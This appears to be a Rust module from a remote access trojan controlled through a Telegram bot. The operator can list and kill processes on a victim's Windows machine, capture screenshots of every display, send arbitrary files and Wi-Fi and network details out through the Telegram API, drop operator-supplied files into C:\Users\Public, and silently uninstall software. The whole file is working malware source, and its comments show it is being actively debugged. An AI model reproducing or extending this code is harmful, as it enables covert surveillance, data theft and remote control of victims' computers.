// BUGFIX #3: was missing imports AND missing 6 functions called from handler.rs:
//   ps, killpid, screenshot, download, wifi, ipinfo, upload
use std::process::Command;
use std::fs;
use std::path::Path;
use reqwest::blocking::Client;
use crate::telegram::{send_message, send_file, escape_html};
use crate::config;

pub fn ps(client: &Client) {
    let out = Command::new("cmd.exe")
        .args(&["/C", "tasklist /FO TABLE /NH"])
        .output();
    match out {
        Ok(o) => {
            let stdout = String::from_utf8_lossy(&o.stdout);
            // BUGFIX #13: was &stdout[0..3500] — panics on UTF-8 boundary.
            //   use chars().take() to slice safely.
            let truncated: String = stdout.chars().take(3500).collect();
            send_message(client, &format!("<b>Processes:</b>\n<pre>{}</pre>", escape_html(&truncated)));
        }
        Err(e) => send_message(client, &format!("<b>Error:</b> <pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn killpid(client: &Client, args: &str) {
    if args.is_empty() {
        return send_message(client, "<b>Error:</b> <pre>Usage: #kp &lt;pid&gt;</pre>");
    }
    let out = Command::new("cmd.exe").args(&["/C", "taskkill", "/F", "/PID", args]).output();
    match out {
        Ok(o) => {
            let stdout = String::from_utf8_lossy(&o.stdout);
            let stderr = String::from_utf8_lossy(&o.stderr);
            let msg = format!("<b>Kill PID {}</b>\n<pre>{}{}</pre>",
                escape_html(args), escape_html(&stdout), escape_html(&stderr));
            send_message(client, &msg);
        }
        Err(e) => send_message(client, &format!("<b>Error:</b> <pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn screenshot(client: &Client) {
    send_message(client, "<b>Screenshot</b>\n<pre>capturing...</pre>");
    // screenshots crate grabs all displays; take first
    let monitors = screenshots::Screen::all().unwrap_or_default();
    for (i, monitor) in monitors.iter().enumerate() {
        let img = match monitor.capture() { Ok(i) => i, Err(_) => continue };
        let path = format!("C:\\Windows\\Temp\\scr_{}.png", i);
        let _ = img.save(&path);
        if Path::new(&path).exists() {
            send_file(client, &path);
            let _ = fs::remove_file(&path);
        }
    }
}

pub fn download(client: &Client, args: &str) {
    if args.is_empty() {
        return send_message(client, "<b>Error:</b> <pre>Usage: #d &lt;path&gt;</pre>");
    }
    let path = args.trim();
    if !Path::new(path).exists() {
        return send_message(client, &format!("<b>Error:</b> <pre>not found: {}</pre>", escape_html(path)));
    }
    if let Ok(meta) = fs::metadata(path) {
        if meta.len() > 50 * 1024 * 1024 {
            return send_message(client, "<b>Error</b>\n<pre>file > 50MB — TG limit. split first.</pre>");
        }
    }
    send_file(client, path);
}

pub fn wifi(client: &Client) {
    let out = Command::new("cmd.exe")
        .args(&["/C", "netsh wlan show profiles"])
        .output();
    match out {
        Ok(o) => {
            let s = String::from_utf8_lossy(&o.stdout);
            let truncated: String = s.chars().take(3500).collect();  // BUGFIX #13
            send_message(client, &format!("<b>WiFi profiles:</b>\n<pre>{}</pre>", escape_html(&truncated)));
        }
        Err(e) => send_message(client, &format!("<b>Error:</b> <pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn ipinfo(client: &Client) {
    let out = Command::new("cmd.exe")
        .args(&["/C", "ipconfig /all"])
        .output();
    match out {
        Ok(o) => {
            let s = String::from_utf8_lossy(&o.stdout);
            let truncated: String = s.chars().take(3500).collect();
            send_message(client, &format!("<b>IP config:</b>\n<pre>{}</pre>", escape_html(&truncated)));
        }
        Err(e) => send_message(client, &format!("<b>Error:</b> <pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

// upload — operator sent a file to the bot, we download it via getFile API
pub fn upload(client: &Client, file_id: &str, file_name: &str) {
    let url = format!("https://api.telegram.org/bot{}/getFile?file_id={}",
        config::bot_token(), file_id);
    let resp = client.get(&url).send();
    let file_path = match resp {
        Ok(r) => {
            let v: serde_json::Value = match r.json() { Ok(v) => v, Err(_) => return };
            v["result"]["file_path"].as_str().unwrap_or("").to_string()
        }
        Err(_) => return,
    };
    if file_path.is_empty() {
        return send_message(client, "<b>Error</b>\n<pre>getFile failed</pre>");
    }
    let dl_url = format!("https://api.telegram.org/file/bot{}/{}",
        config::bot_token(), file_path);
    let target = format!("C:\\Users\\Public\\{}", file_name);
    let resp = client.get(&dl_url).send();
    match resp {
        Ok(r) => {
            if let Ok(bytes) = r.bytes() {
                if fs::write(&target, &bytes).is_ok() {
                    return send_message(client, &format!(
                        "<b>Upload</b>\n<pre>saved to {}</pre>", escape_html(&target)
                    ));
                }
            }
            send_message(client, "<b>Error</b>\n<pre>write failed</pre>");
        }
        Err(e) => send_message(client, &format!("<b>Error</b>\n<pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn list_apps(client: &Client) {
    let ps_cmd = "Get-ItemProperty HKLM:\\Software\\Wow6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Select-Object DisplayName, DisplayVersion, Publisher | Format-Table -AutoSize | Out-String -Width 4096";
    let out = Command::new("powershell").args(&["-NoProfile", "-Command", ps_cmd]).output();
    match out {
        Ok(o) => {
            let stdout = String::from_utf8_lossy(&o.stdout);
            let truncated: String = stdout.chars().take(3500).collect();   // BUGFIX #13
            send_message(client, &format!("<b>Installed Apps:</b>\n<pre>{}</pre>", escape_html(&truncated)));
        }
        Err(e) => send_message(client, &format!("<b>Error:</b> <pre>{}</pre>", escape_html(&e.to_string()))),
    }
}

pub fn uninstall_app(client: &Client, args: &str) {
    if args.is_empty() {
        return send_message(client, "<b>Error:</b> <pre>Usage: #uninstall &lt;app_name&gt;</pre>");
    }
    let cmd = format!("winget uninstall --name \"{}\" --silent --accept-source-agreements", args);
    let out = Command::new("cmd.exe").args(&["/C", &cmd]).output();
    match out {
        Ok(o) => {
            let stdout = String::from_utf8_lossy(&o.stdout);
            send_message(client, &format!("<b>Uninstall Result:</b>\n<pre>{}</pre>", escape_html(&stdout)));
        }
        Err(e) => send_message(client, &format!("<b>Error:</b> <pre>{}</pre>", escape_html(&e.to_string()))),
    }
}